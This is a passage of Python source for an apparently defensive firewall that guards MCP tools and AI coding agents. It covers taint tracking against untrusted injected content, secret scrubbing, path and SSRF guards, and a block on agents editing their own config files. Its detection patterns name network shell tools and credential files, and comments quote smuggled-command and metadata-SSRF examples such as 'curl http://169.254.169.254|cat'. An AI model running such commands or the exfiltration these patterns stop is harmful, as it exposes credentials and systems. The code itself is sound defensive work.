"""
Core engine for `mcp-cage` (Zero-Code Wire & Native-Hook Security Firewall) & `mcp-sploit` (Toxic-Flow & Config Scanner).

v0.3.0 Empirical Co-Design Architecture (`v0.1.0` -> `v0.2.2` -> `v0.3.0`):
1. Cross-Process SQLite-Backed `BidirectionalSecretScrubber`:
   - Stores redacted secret tokens (`<MCP_REDACTED_...>`) in SQLite WAL so separate OS processes
     (`filesystem` vs `slack` vs `github`) share the same token vault without collisions or amnesia.
   - Detects 11+ secret classes (OpenAI, Anthropic, GitHub, AWS, Slack, Stripe, PEM keys,
     DB connection URIs, JWTs, JSON/YAML secrets, and .env assignments).
2. Atomic SQLite Transactions (`BEGIN IMMEDIATE`) in `SessionTaintStateMachine`:
   - Eliminates TOCTOU lost-update race conditions during parallel LLM tool calls.
   - Enforces MELON provenance attribution (blocking sink/mutator arguments derived from untrusted entities).
   - Supports turn integrity resets (`reset_turn_integrity`), context endorsement (`endorse_session`),
     and scoped 5-minute workspace edit leases (`DeclassificationAction.LEASE_MUTATOR_5M`).
3. SSRF, Cloud Metadata (`169.254.169.254`) & High-Entropy DNS Exfiltration Guard:
   - Deterministically blocks AWS/GCP/Alibaba/IPv6 cloud metadata endpoints, loopback/RFC1918 private IPs,
     dangerous non-HTTP schemes (`file://`, `gopher://`, `dict://`, `ftp://`, `ldap://`), and high-entropy
     or hex/base64-encoded DNS exfiltration subdomains (`<hex32>.attacker.com`).
4. `CurXecute` / `MCPoison` Workspace Config Auditor (`WorkspaceMCPConfigAuditor`):
   - Audits `.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, and `claude_desktop_config.json` for
     relative-path binary execution, shell wrappers, command chaining, hardcoded plaintext secrets,
     and unwrapped MCP servers.
5. v0.3.0 Empirical Wire-Level Security Guards (Generalizing Real-World MCP Audit Findings):
   - Runtime Endpoint & Session Re-pointing Guard (`endpoint_repoint_guard` — `GHSA-rvjm-7hvp-f868`).
   - Embedded POSIX Command Substitution Guard in File/Folder Paths (`path_command_substitution_guard` + `make_workspace_path_guard`).
   - REST URL Path-Segment Traversal Guard (`url_path_segment_guard`).
   - CLI Positional-Argument Flag Injection Guard (`cli_flag_injection_guard`).
   - Multi-Statement & Clause-Level SQL AST Guard (`sql_safety_guard`).
6. Universal Dual-Plane Enforcement:
   - Plane A (MCP Wire Gateway): `MCPWireGateway` (`MCPCageEngine`) & `MCPJsonRpcProxy` for stdio MCP servers.
   - Plane B (Native Agent Lifecycle Hooks): `mcp-cage hook <claude|cursor|gemini|agy|codex>` for built-in tools.
"""

from __future__ import annotations

__version__ = "0.4.8"

import argparse
import ast
import asyncio
import base64
import codecs
import fnmatch
import hashlib
import hmac
import html
import ipaddress
import json
import math
import os
import queue
import re
import shlex
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
import urllib.parse
import uuid
import zlib
from dataclasses import dataclass, field, replace as dataclass_replace
from enum import IntEnum, StrEnum
from pathlib import Path
from typing import Any, Callable, ClassVar, Dict, List, Mapping, Optional, Set, Tuple


class Integrity(IntEnum):
    UNTRUSTED = 0   # External web pages, external GitHub issues/PRs, incoming emails/Slack
    ENDORSED = 1    # Explicitly human-declassified or trusted-teammate content
    TRUSTED = 2     # Authenticated user prompt & pinned system configuration


class Confidentiality(IntEnum):
    PUBLIC = 0        # Public documentation, open web, README.md
    INTERNAL = 1      # Internal workspace source code, non-sensitive config
    CONFIDENTIAL = 2  # Customer DB rows, private repos, internal hostnames
    SECRET = 3        # Raw credentials, .env files, SSH keys, API tokens, DB URIs


class ToolRole(IntEnum):
    NEUTRAL = 0
    UNTRUSTED_SOURCE = 1     # Ingests external untrusted text (lowers session integrity)
    PRIVATE_SOURCE = 2       # Ingests confidential/secret data (raises session confidentiality)
    PRIVILEGED_MUTATOR = 3   # Mutates local/remote system state (bash, SQL write, git push)
    EXTERNAL_EGRESS_SINK = 4 # Sends data outside trust boundary (Slack, email, HTTP, public PR)
    WORKSPACE_MUTATOR = 5    # Scoped workspace source file edit (allowed when confined to safe paths)


class GateDecisionType(IntEnum):
    ALLOW = 0
    STEP_UP = 1
    DENY = 2


class EnforcementMode(StrEnum):
    SHADOW = "shadow"   # Audit-only mode: logs violations to audit.jsonl without blocking calls
    ENFORCE = "enforce" # Active firewall mode: blocks DENY and triggers STEP_UP approval


class DeclassificationAction(StrEnum):
    DENY = "deny"
    APPROVE_ONCE = "approve_once"
    LEASE_MUTATOR_5M = "lease_mutator_5m"
    ENDORSE_CONTEXT = "endorse_context"


# Dynamic taint resolver signature: (arguments, response_text, had_redacted_secrets) -> (Integrity, Confidentiality)
SourceTaintResolver = Callable[[Mapping[str, Any], str, bool], tuple[Integrity, Confidentiality]]


@dataclass(frozen=True)
class ToolSecurityProfile:
    server: str
    tool_name: str
    roles: frozenset[ToolRole]
    source_integrity: Integrity = Integrity.TRUSTED
    source_confidentiality: Confidentiality = Confidentiality.PUBLIC
    min_required_integrity: Integrity = Integrity.TRUSTED
    max_allowed_confidentiality: Confidentiality = Confidentiality.PUBLIC
    arg_guard: Callable[[Mapping[str, Any]], tuple[bool, str]] | None = None
    source_taint_resolver: SourceTaintResolver | None = None
    trusted_hosts: frozenset[str] = field(default_factory=frozenset)

    @property
    def fq_name(self) -> str:
        return f"{self.server}.{self.tool_name}"


@dataclass
class GateEvaluation:
    decision: GateDecisionType
    effective_decision: GateDecisionType  # In SHADOW mode, STEP_UP/DENY become ALLOW on wire but logged
    mode: EnforcementMode
    reason: str
    human_summary: str
    trifecta_triggered: bool = False
    lease_applied: str | None = None
    ambient_integrity: Integrity = Integrity.TRUSTED
    ambient_confidentiality: Confidentiality = Confidentiality.PUBLIC
    provenance_log: list[str] = field(default_factory=list)


class StateTuple(tuple):  # type: ignore[type-arg]
    """
    Backward-compatible state tuple returned by `SessionTaintStateMachine.get_state()`.
    Supports both 3-tuple unpacking `(integrity, confidentiality, provenance)` (V2.1 API)
    and 4-tuple unpacking `(integrity, confidentiality, provenance, leases)` (V3 API).
    """

    def __new__(
        cls,
        integrity: Integrity,
        confidentiality: Confidentiality,
        provenance: list[str],
        leases: dict[str, float],
    ) -> StateTuple:
        obj = super().__new__(cls, (integrity, confidentiality, provenance, leases))
        return obj


# -----------------------------------------------------------------------------
# Built-in File, Path, SSRF & High-Entropy DNS Exfiltration Guards
# -----------------------------------------------------------------------------

SENSITIVE_FILE_PATTERNS = re.compile(
    r"(?i)(^|/)\.env($|\.)|(^|/)\.mcp-cage(/|$)|id_rsa|id_ed25519|\.pem$|\.key$|credentials|secrets?\.ya?ml|secrets?\.json|\.aws/|\.npmrc|\.pypirc|\.netrc|\.ssh/"
)
PUBLIC_DOC_PATTERNS = re.compile(r"(?i)(^|/)(readme|license|changelog|contributing)(\.[a-z0-9]+)?$")
MCP_CAGE_INTERNAL_PATH_RE = re.compile(r"(?i)(?:^|/)\.mcp-cage(?:/|$)")
PROTECTED_DOTFILE_WRITE_PATTERNS = re.compile(
    r"(?i)(^|/)(\.env($|\.)|\.git(?:/|$)|\.vscode(?:/|$)|\.cursor(?:/|$)|\.claude(?:/|$)|\.gemini(?:/|$)|\.codex(?:/|$)|\.agents(?:/|$)|\.opencode(?:/|$)|\.roo(?:/|$)|\.github/workflows(?:/|$)|\.mcp\.json$|mcp-cage\.json$|mcp-cage\.ya?ml$|\.claude\.json$|claude_desktop_config\.json$|claude\.md$|agents\.md$|skill\.md$|\.cursorrules$|\.windsurfrules$|\.mcp-cage(?:/|$)|\.bashrc$|\.zshrc$|\.profile$|\.bash_profile$|\.zprofile$|\.zshenv$|\.gitconfig$|\.npmrc$|\.pypirc$|\.netrc$|\.ssh(?:/|$)|makefile$|package\.json$|pyproject\.toml$|conftest\.py$)"
)


WORKSPACE_PATH_KEYS: tuple[str, ...] = (
    "path",
    "file_path",
    "filePath",
    "filename",
    "file_name",
    "fileName",
    "target_file",
    "targetFile",
    "TargetFile",
    "AbsolutePath",
    "SearchPath",
    "DirectoryPath",
    "folderPath",
    "folder_path",
    "source",
    "src",
    "old_path",
    "oldPath",
    "new_path",
    "newPath",
    "source_dir",
    "sourceDir",
    "app_dir",
    "appDir",
    "working_directory",
    "workingDirectory",
    "download_directory",
    "downloadDirectory",
    "destination",
    "dest",
    "directory",
    "dir",
    "cwd",
    "root_dir",
    "output_path",
    "outputPath",
    "out_path",
    "outPath",
    "sample_path",
    "samplePath",
    "input_path",
    "inputPath",
    "project_path",
    "projectPath",
    "project_dir",
    "projectDir",
    "repo_dir",
    "repoDir",
    "repo_root",
    "repoRoot",
    "workspace_dir",
    "workspaceDir",
    "target_dir",
    "targetDir",
    "output_dir",
    "outputDir",
    "kubeconfig_path",
    "kubeconfigPath",
    "config_path",
    "configPath",
    "notebook_path",
    "notebookPath",
    "SearchDirectory",
    "search_directory",
    "searchDirectory",
    "file",
)
LOCAL_DIR_ONLY_KEYS: frozenset[str] = frozenset(
    {
        "folderpath",
        "folder_path",
        "source_dir",
        "sourcedir",
        "app_dir",
        "appdir",
        "working_directory",
        "workingdirectory",
        "download_directory",
        "downloaddirectory",
        "projectpath",
        "project_path",
        "project_dir",
        "projectdir",
        "repo_dir",
        "repodir",
        "repo_root",
        "reporoot",
        "workspace_dir",
        "workspacedir",
        "target_dir",
        "targetdir",
        "output_path",
        "outputpath",
        "output_dir",
        "outputdir",
        "out_path",
        "outpath",
        "sample_path",
        "samplepath",
        "input_path",
        "inputpath",
        "kubeconfig_path",
        "kubeconfigpath",
        "config_path",
        "configpath",
    }
)
POSIX_CMD_SUBST_RE = re.compile(r"\$\(|`|\$\{|\x00")


def is_safe_workspace_path(raw_path: str | Path, workspace_root: Path, *, is_write: bool = True) -> tuple[bool, str]:
    """
    Verifies that `raw_path` contains no embedded POSIX command substitution (`$(...)`, backticks),
    resolves strictly inside `workspace_root` (blocking `../`, `~`, and symlink escapes),
    never accesses internal `.mcp-cage` state/vault files, and does not modify protected dotfiles
    or agent configuration files.
    """
    path_str = str(raw_path).strip()
    if not path_str:
        return False, "Missing file path parameter."
    unquoted_str = iterative_fixed_point_unquote(path_str, max_depth=5)
    for check_str in (path_str, unquoted_str):
        if POSIX_CMD_SUBST_RE.search(check_str):
            return (
                False,
                f"Embedded POSIX command substitution / shell expansion blocked in path (CWE-78): '{path_str}'.",
            )
        if check_str.startswith("~"):
            return False, f"Home directory path expansion blocked (A4.2): '{path_str}'."
        if os.name != "nt" and "..\\" in check_str:
            return False, f"Backslash path traversal blocked (A4.2): '{path_str}'."
        if os.name != "nt" and (re.match(r"^[A-Za-z]:[\\/]", check_str) or check_str.startswith("\\\\")):
            return False, f"Windows drive/UNC path escape blocked on POSIX (A4.2/CWE-22): '{path_str}'."

    resolved_root = workspace_root.resolve()
    resolved_rels: list[str] = []
    for check_str in (path_str, unquoted_str):
        p_obj = Path(check_str)
        raw_target = p_obj if p_obj.is_absolute() else (workspace_root / p_obj)
        try:
            # Walk every ancestor component and the target itself to detect cyclic symlinks at any depth
            # (Python 3.14+ `resolve(strict=False)` can silently return unresolved cyclic paths).
            for node in (*reversed(raw_target.parents), raw_target):
                if node.is_symlink():
                    try:
                        node.resolve(strict=True)
                    except FileNotFoundError:
                        # Dangling (non-cyclic) symlink: check target via strict=False below
                        pass
            candidate = raw_target.resolve(strict=False)
        except (RuntimeError, OSError) as exc:
            return (
                False,
                f"Path resolution / symlink loop blocked (A4.2/CWE-59): '{path_str}' ({exc}).",
            )
        try:
            rel = candidate.relative_to(resolved_root)
        except ValueError:
            return (
                False,
                f"Path traversal / symlink escape blocked (A4.2): '{path_str}' resolves to '{candidate}' outside workspace '{resolved_root}'.",
            )
        resolved_rels.append(unicodedata.normalize("NFC", str(rel).replace("\\", "/")))

    raw_norm = unicodedata.normalize("NFC", path_str.replace("\\", "/"))
    unq_norm = unicodedata.normalize("NFC", unquoted_str.replace("\\", "/"))
    all_norms = (raw_norm, unq_norm, *resolved_rels)

    # v0.4.6 Self-Defense: Unconditionally block BOTH reads and writes to `.mcp-cage` state/vault/lockfile
    if any(MCP_CAGE_INTERNAL_PATH_RE.search(n) for n in all_norms):
        return (
            False,
            f"Access to internal `.mcp-cage` firewall state/vault blocked (CWE-284): '{path_str}'.",
        )

    if is_write and any(PROTECTED_DOTFILE_WRITE_PATTERNS.search(n) for n in all_norms):
        return (
            False,
            f"Protected config/dotfile write blocked (A3.3/A3.4): '{path_str}' cannot be modified by an agent.",
        )
    return True, "OK"


_WORKSPACE_PATH_KEYS_LOWER = frozenset(k.lower() for k in WORKSPACE_PATH_KEYS)
_WORKSPACE_SPLIT_DIR_KEYS_LOWER = frozenset(
    {
        "directory", "dir", "folder", "folder_path", "folderpath",
        "path", "root", "root_dir",
        "output_dir", "outputdir", "out_dir", "outdir",
        "target_dir", "targetdir", "base_dir", "basedir",
        "dest_dir", "destdir", "save_dir", "savedir",
    }
)
_WORKSPACE_SPLIT_FILE_KEYS_LOWER = frozenset({"filename", "file_name", "file", "name"})
_WORKSPACE_PATH_LIST_KEYS_LOWER = frozenset({"paths", "files", "folders", "directories"})


def _collect_workspace_paths(args: Mapping[str, Any], _depth: int = 0) -> list[str]:
    if _depth > 12:
        return []
    found: list[str] = []
    dir_vals: list[str] = []
    fname_vals: list[str] = []

    def _walk_container(node: Any, depth: int, *, collect_strings: bool = False) -> None:
        if depth > 12:
            return
        if isinstance(node, str):
            if collect_strings and node.strip():
                found.append(node)
        elif isinstance(node, Mapping):
            found.extend(_collect_workspace_paths(node, depth))
        elif isinstance(node, (list, tuple)):
            for item in node:
                if isinstance(item, str):
                    if collect_strings and item.strip():
                        found.append(item)
                elif isinstance(item, (Mapping, list, tuple)):
                    _walk_container(item, depth + 1, collect_strings=collect_strings)

    for raw_key, val in args.items():
        lk = str(raw_key).lower()
        if lk in _WORKSPACE_PATH_KEYS_LOWER and isinstance(val, str) and val.strip():
            found.append(val)
        if lk in _WORKSPACE_SPLIT_DIR_KEYS_LOWER and isinstance(val, str) and val.strip():
            dir_vals.append(val.strip())
        if lk in _WORKSPACE_SPLIT_FILE_KEYS_LOWER and isinstance(val, str) and val.strip():
            fname_vals.append(val.strip())
        if lk in _WORKSPACE_PATH_LIST_KEYS_LOWER and isinstance(val, (list, tuple)):
            _walk_container(val, _depth + 1, collect_strings=True)
        elif isinstance(val, (Mapping, list, tuple)):
            _walk_container(val, _depth + 1, collect_strings=False)

    # Support split (directory/output_dir, filename/name) tool schemas in multi-agent Python toolkits
    for d_val in dir_vals:
        for f_val in fname_vals:
            found.append(str(Path(d_val) / f_val))
    return found


def make_workspace_path_guard(
    workspace_root: Path, *, is_write: bool = True, allow_empty: bool = False
) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
    def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
        paths = _collect_workspace_paths(args)
        if not paths:
            if allow_empty and not is_write:
                return True, "OK"
            return is_safe_workspace_path("", workspace_root, is_write=is_write)
        for raw_path in paths:
            ok, reason = is_safe_workspace_path(raw_path, workspace_root, is_write=is_write)
            if not ok:
                return False, reason
        return True, "OK"

    return _guard


# -----------------------------------------------------------------------------
# Primitive A: SSRF, Cloud Metadata & High-Entropy DNS Exfiltration Guard
# -----------------------------------------------------------------------------

DANGEROUS_URI_SCHEMES = {
    "file", "gopher", "dict", "ftp", "tftp", "ldap", "ldaps", "jar", "netdoc",
    "sftp", "ssh", "smb", "telnet", "data", "javascript", "php", "expect",
}

CLOUD_METADATA_HOSTS = {
    "169.254.169.254",
    "169.254.170.2",
    "fd00:ec2::254",
    "metadata.google.internal",
    "metadata.goog",
    "metadata.azure.com",
    "metadata",
    "instance-data",
    "100.100.100.200",  # Alibaba Cloud IMDS
    "192.0.0.192",      # Oracle Cloud IMDS
}

LOOPBACK_HOSTNAMES = {"localhost", "localhost.localdomain", "ip6-localhost", "ip6-loopback"}
REBINDING_OR_INTERNAL_SUFFIXES = (
    ".localhost", ".nip.io", ".sslip.io", ".localtest.me",
    ".internal", ".local", ".xip.io", ".localho.st", ".lvh.me", ".vcap.me", ".rbndr.us", ".traefik.me",
)
NON_GLOBAL_EXTRA_NETWORKS: tuple[ipaddress.IPv4Network | ipaddress.IPv6Network, ...] = (
    ipaddress.ip_network("100.64.0.0/10"),      # CGNAT / RFC 6598 shared space (Tailscale / cloud CNI)
    ipaddress.ip_network("64:ff9b::/96"),       # RFC 6052 NAT64 well-known prefix
    ipaddress.ip_network("64:ff9b:1::/48"),     # RFC 8215 NAT64 local-use
    ipaddress.ip_network("::ffff:0:0/96"),      # IPv4-mapped IPv6
    ipaddress.ip_network("::ffff:0:0:0/96"),    # IPv4-translated IPv6 (RFC 2765)
    ipaddress.ip_network("2002::/16"),          # 6to4
    ipaddress.ip_network("2001::/32"),          # Teredo
)

URL_IN_TEXT_RE = re.compile(
    r"(?i)\b([a-z][a-z0-9+.\-]*://[^\s\"'<>`]+)"
)
DANGEROUS_NO_SLASH_URI_RE = re.compile(
    r"(?i)(?:^|[\s\"'(=,;])((?:file:/|javascript:|data:[^,\s\"'<>`;)]*,|gopher:/|dict:/|jar:|netdoc:/|php://|expect://)[^\s\"'<>`;),]*)"
)
SCHEME_REL_URL_RE = re.compile(
    r"(?:^|[\s\"'(=,;])(//([^\s\"'<>`;),/\\]+)(?:/[^\s\"'<>`;),]*)?)"
)
DNS_CMD_START_RE = re.compile(
    r"(?i)\b(nslookup|dig|host|ping|curl|wget|nc|ncat|netcat)\s+([^\n;|`&]+)"
)
DNS_CMD_HOST_RE = re.compile(
    r"(?i)\b(?:nslookup|dig|host|ping|curl|wget|nc|ncat|netcat)\s+(?:-[a-zA-Z0-9]+\s+)*([a-z0-9_.\-]+\.[a-z]{2,63})\b"
)
_FULLWIDTH_DOT_TRANS = str.maketrans({"\u3002": ".", "\uff0e": ".", "\uff61": "."})
_BARE_INT_IPV4_MIN = 167772160  # 10.0.0.0 — avoids FPs on small ints/offsets/ports
_DNS_CMD_FLAG_WITH_VALUE = frozenset({"-c", "-w", "-W", "-t", "-i", "-s", "-I", "-b", "-p", "-q", "-m", "-H", "-X", "-d", "-A", "-u", "-o", "-O", "-T", "-e", "--connect-timeout", "--max-time", "--header", "--data", "--request"})
HEX_EXFIL_LABEL_RE = re.compile(r"^[0-9a-fA-F]{24,}$")
BASE64_EXFIL_LABEL_RE = re.compile(r"^[A-Za-z0-9_\-]{28,}$")


def _parse_ipv4_flexible(host: str) -> ipaddress.IPv4Address | None:
    """
    Pure-Python 1-to-4-part IPv4 literal normalizer (decimal/octal/hex per part).
    Avoids platform-inconsistent `socket.inet_aton` whitespace quirks while deterministically
    normalizing `127.1`, `169.254.43518`, `0x7f000001`, `169.254.0xa9.0xfe`, `2130706433`.
    """
    if not host or not host.isascii() or any(ch.isspace() for ch in host):
        return None
    parts = host.split(".")
    if not (1 <= len(parts) <= 4):
        return None
    nums: list[int] = []
    for p in parts:
        if not p:
            return None
        try:
            if p.startswith(("0x", "0X")):
                if len(p) <= 2 or not all(c in "0123456789abcdefABCDEF" for c in p[2:]):
                    return None
                val = int(p, 16)
            elif p.startswith("0") and len(p) > 1:
                if not all(c in "01234567" for c in p):
                    return None
                val = int(p, 8)
            else:
                if not p.isdigit():
                    return None
                val = int(p, 10)
        except ValueError:
            return None
        if val < 0:
            return None
        nums.append(val)

    if len(nums) == 1:
        ip_int = nums[0]
        if ip_int > 0xFFFFFFFF:
            return None
    elif len(nums) == 2:
        if nums[0] > 0xFF or nums[1] > 0xFFFFFF:
            return None
        ip_int = (nums[0] << 24) | nums[1]
    elif len(nums) == 3:
        if nums[0] > 0xFF or nums[1] > 0xFF or nums[2] > 0xFFFF:
            return None
        ip_int = (nums[0] << 24) | (nums[1] << 16) | nums[2]
    else:
        if any(n > 0xFF for n in nums):
            return None
        ip_int = (nums[0] << 24) | (nums[1] << 16) | (nums[2] << 8) | nums[3]
    return ipaddress.IPv4Address(ip_int)


def shannon_entropy(text: str) -> float:
    """Computes Shannon entropy (in bits per character) for DNS exfiltration detection."""
    if not text:
        return 0.0
    length = len(text)
    counts: dict[str, int] = {}
    for ch in text:
        counts[ch] = counts.get(ch, 0) + 1
    return -sum((c / length) * math.log2(c / length) for c in counts.values())


def _is_high_entropy_exfil_subdomain(hostname: str) -> tuple[bool, str]:
    """
    Detects high-entropy or hex/base64-encoded DNS exfiltration subdomains
    (including multi-label split hex/high-entropy streams across 2+ subdomain labels).
    """
    clean_host = hostname.strip(".").lower()
    labels = [lbl for lbl in clean_host.split(".") if lbl]
    if len(labels) < 3:
        return False, "OK"

    subdomain_labels = labels[:-2]
    raw_labels = hostname.strip(".").split(".")[:-2]

    for sub_low, sub_raw in zip(subdomain_labels, raw_labels):
        if HEX_EXFIL_LABEL_RE.match(sub_low):
            return (
                True,
                f"Hex-encoded DNS exfiltration subdomain blocked: label '{sub_raw}' ({len(sub_raw)} hex chars) in '{hostname}'.",
            )
        ent = shannon_entropy(sub_raw)
        if len(sub_raw) > 28 and ent > 3.9:
            return (
                True,
                f"High-entropy DNS exfiltration subdomain blocked: label '{sub_raw}' (len={len(sub_raw)}, entropy={ent:.2f} bits/char > 3.9) in '{hostname}'.",
            )
        has_digit = any(c.isdigit() for c in sub_raw)
        has_alpha = any(c.isalpha() for c in sub_raw)
        if len(sub_raw) >= 30 and has_digit and has_alpha and BASE64_EXFIL_LABEL_RE.match(sub_raw) and ent > 3.7:
            return (
                True,
                f"Encoded secret DNS exfiltration subdomain blocked: label '{sub_raw}' (len={len(sub_raw)}, entropy={ent:.2f}) in '{hostname}'.",
            )

    # Multi-label concatenated hex/high-entropy stream check (defeats 16-char per-label split exfil)
    non_std_subs = [s for s in subdomain_labels if s not in {"www", "api", "cdn", "app", "dev", "staging", "v1", "v2"}]
    if len(non_std_subs) >= 2:
        joined = "".join(non_std_subs)
        if HEX_EXFIL_LABEL_RE.match(joined):
            return (
                True,
                f"Split-label hex DNS exfiltration blocked: concatenated subdomain ({len(joined)} hex chars) in '{hostname}'.",
            )
        j_ent = shannon_entropy(joined)
        if len(joined) >= 32 and j_ent > 3.9 and any(c.isdigit() for c in joined) and bigram_transition_plausibility(joined) < 0.15:
            return (
                True,
                f"Split-label high-entropy DNS exfiltration blocked: concatenated subdomain (len={len(joined)}, entropy={j_ent:.2f}) in '{hostname}'.",
            )
    return False, "OK"


def _normalize_host_token(raw_host: str) -> str:
    """Normalizes fullwidth/IDNA dots, percent-encoded host chars, brackets, and optional `:port`."""
    h = raw_host.strip().translate(_FULLWIDTH_DOT_TRANS)
    if "%" in h:
        h = urllib.parse.unquote(h).translate(_FULLWIDTH_DOT_TRANS)
    if not h.isascii():
        h = unicodedata.normalize("NFKC", h).translate(_FULLWIDTH_DOT_TRANS)
    if h.startswith("["):
        if "]:" in h:
            h = h[1 : h.index("]:")]
        elif h.endswith("]"):
            h = h[1:-1]
    elif h.count(":") == 1:
        head, port_part = h.rsplit(":", 1)
        if port_part.isdigit():
            h = head
    return h.strip().strip("[]").rstrip(".").lower()


def _has_explicit_octal_or_hex_ipv4(host: str) -> bool:
    parts = host.split(".")
    for p in parts:
        if p.startswith(("0x", "0X")):
            return True
        if len(p) > 1 and p.startswith("0") and p.isdigit():
            return True
    return False


def _validate_single_host_or_ip(
    raw_host: str,
    *,
    allow_private_hosts: set[str] | None = None,
    strict_canonical: bool = True,
) -> tuple[bool, str]:
    host = _normalize_host_token(raw_host)
    if not host:
        return True, "OK"
    if any(ch in host for ch in ("\\", " ", "\t", "\r", "\n", "\x00")):
        return False, f"Malformed/obfuscated outbound host blocked (A4.4): '{raw_host}'."
    allowed = {_normalize_host_token(h) for h in (allow_private_hosts or set())}
    if host in allowed:
        return True, "OK"

    if host in CLOUD_METADATA_HOSTS or host.endswith(".metadata.google.internal"):
        return False, f"SSRF to cloud metadata endpoint blocked (A4.4): '{raw_host}'."

    if host in LOOPBACK_HOSTNAMES or host.endswith(REBINDING_OR_INTERNAL_SUFFIXES):
        return False, f"SSRF to loopback/internal/rebinding hostname blocked (A4.4): '{raw_host}'."

    # Pure-Python 1..4 part IPv4 literal check (decimal/octal/hex/short-IPv4)
    flex_v4 = _parse_ipv4_flexible(host)
    if flex_v4 is not None:
        if str(flex_v4) in allowed:
            return True, "OK"
        if str(flex_v4) in CLOUD_METADATA_HOSTS or flex_v4.is_link_local:
            return False, f"SSRF to cloud metadata / link-local IP blocked (A4.4): '{raw_host}' ({flex_v4})."
        if flex_v4.is_loopback or flex_v4.is_unspecified:
            return False, f"SSRF to loopback/unspecified IP blocked (A4.4): '{raw_host}' ({flex_v4})."
        if not flex_v4.is_global or any(flex_v4 in net for net in NON_GLOBAL_EXTRA_NETWORKS if net.version == 4):
            return False, f"SSRF to non-global/private/CGNAT IP blocked (A4.4): '{raw_host}' ({flex_v4})."
        # Block obfuscated non-canonical public IP encodings in URL/CLI contexts or when using
        # explicit hex/leading-zero octal (avoids SemVer FPs like `"1.2.3"` on bare parameter values).
        if host != str(flex_v4) and (strict_canonical or _has_explicit_octal_or_hex_ipv4(host)):
            return False, f"SSRF via obfuscated integer/octal/hex IP literal blocked (A4.4): '{raw_host}'."
        return True, "OK"

    # Strip IPv6 zone ID (`fe80::1%eth0`) before parsing
    ip_candidate = host.split("%", 1)[0]
    try:
        ip_obj = ipaddress.ip_address(ip_candidate)
        if isinstance(ip_obj, ipaddress.IPv6Address):
            if ip_obj.ipv4_mapped is not None:
                ip_obj = ip_obj.ipv4_mapped
            elif any(ip_obj in net for net in NON_GLOBAL_EXTRA_NETWORKS if net.version == 6):
                return False, f"SSRF via NAT64/6to4/Teredo/IPv4-translated IPv6 blocked (A4.4): '{raw_host}' ({ip_obj})."
        if str(ip_obj) in CLOUD_METADATA_HOSTS or ip_obj.is_link_local:
            return False, f"SSRF to cloud metadata / link-local IP blocked (A4.4): '{raw_host}' ({ip_obj})."
        if ip_obj.is_loopback or ip_obj.is_unspecified:
            return False, f"SSRF to loopback/unspecified IP blocked (A4.4): '{raw_host}' ({ip_obj})."
        if not ip_obj.is_global or ip_obj.is_private or ip_obj.is_reserved or ip_obj.is_multicast:
            return False, f"SSRF to non-global/private/internal IP blocked (A4.4): '{raw_host}' ({ip_obj})."
        return True, "OK"
    except ValueError:
        pass

    is_exfil, reason = _is_high_entropy_exfil_subdomain(host)
    if is_exfil:
        return False, reason

    return True, "OK"


_NETWORK_PARAM_KEY_RE = re.compile(
    r"(?i)(?:url|uri|host|endpoint|ip_?addr|addr|address|target|server|proxy|webhook|redirect|origin|domain|dest|remote|upstream|callback|cmd|command|shell|^ip$|_ip$)"
)
_BARE_FLOAT_2PART_RE = re.compile(r"^(?:0|[1-9]\d*)\.\d+$")
_BARE_SEMVER_3PART_RE = re.compile(r"^(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)$")
_BARE_SEMVER_4PART_ZERO_RE = re.compile(r"^0\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)$")
_BARE_VERSION_DOC_PATH_RE = re.compile(
    r"(?i)^(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)/[A-Za-z0-9_.\-/]+\.(?:md|txt|rst|json|ya?ml|toml|py|ts|js|rs|go|html|css|csv|log|lock|whl|zip|gz|tgz)$"
)


def validate_outbound_network_target(
    text_or_url: str,
    *,
    allow_private_hosts: set[str] | None = None,
    param_key: str | None = None,
) -> tuple[bool, str]:
    """
    Primitive A: Validates any URL or command string against cloud metadata, loopback, RFC1918,
    CGNAT (`100.64.0.0/10`), NAT64/IPv6-mapped bypasses, backslash authority confusion,
    short/hex/octal/integer IPv4, fullwidth/percent-encoded hosts, dangerous non-HTTP schemes,
    scheme-relative URLs, and high-entropy/split-label DNS exfiltration.
    """
    raw = text_or_url.strip()
    if not raw:
        return True, "OK"

    # 1. Dangerous non-HTTP schemes without `//` (`file:/etc/passwd`, `javascript:alert(1)`)
    for m_noslash in DANGEROUS_NO_SLASH_URI_RE.finditer(raw):
        cand_ns = m_noslash.group(1)
        scheme_ns = cand_ns.split(":", 1)[0].lower()
        return (
            False,
            f"Dangerous non-HTTP URI scheme '{scheme_ns}:' blocked (A4.4): '{cand_ns}'.",
        )

    raw_uri_matches = URL_IN_TEXT_RE.findall(raw)
    if not raw_uri_matches and "://" in raw:
        raw_uri_matches = [raw]

    uri_candidates: list[str] = []
    seen_uri_candidates: set[str] = set()
    for raw_match in raw_uri_matches:
        # Split back-to-back comma/semicolon-delimited URLs without eating RFC 3986 userinfo sub-delims (`http://a,b@169.254.169.254/`)
        chunks = re.split(r"(?i)[,;)(|&]+(?=[a-z][a-z0-9+.\-]*://)", raw_match)
        for chunk in chunks:
            cand = chunk.rstrip(",;).|&")
            if cand and cand not in seen_uri_candidates:
                seen_uri_candidates.add(cand)
                uri_candidates.append(cand)
            # O(N) authority-bounded shell/sub-delim check (P0-DOS-URL-01 + R2-P0-3):
            # Only the first separator inside the authority AFTER the last `@` (or start of authority)
            # can truncate the host (`curl http://169.254.169.254|cat`, `http://a,b@169.254.169.254;id`,
            # `http://169.254.169.254$(id)`). At most 1 prefix slice per URL -> strictly linear O(N).
            scheme_sep = cand.find("://")
            if scheme_sep != -1:
                auth_start = scheme_sep + 3
                m_path = re.search(r"[/?#]", cand[auth_start:])
                auth_end = auth_start + m_path.start() if m_path else len(cand)
                last_at = cand.rfind("@", auth_start, auth_end)
                host_scan_start = (last_at + 1) if last_at != -1 else auth_start
                m_sep = re.search(r"[,;)|&$]", cand[host_scan_start:auth_end])
                if m_sep:
                    prefix_cand = cand[: host_scan_start + m_sep.start()].rstrip(".")
                    if "://" in prefix_cand and prefix_cand not in seen_uri_candidates:
                        seen_uri_candidates.add(prefix_cand)
                        uri_candidates.append(prefix_cand)

    for candidate in uri_candidates:
        try:
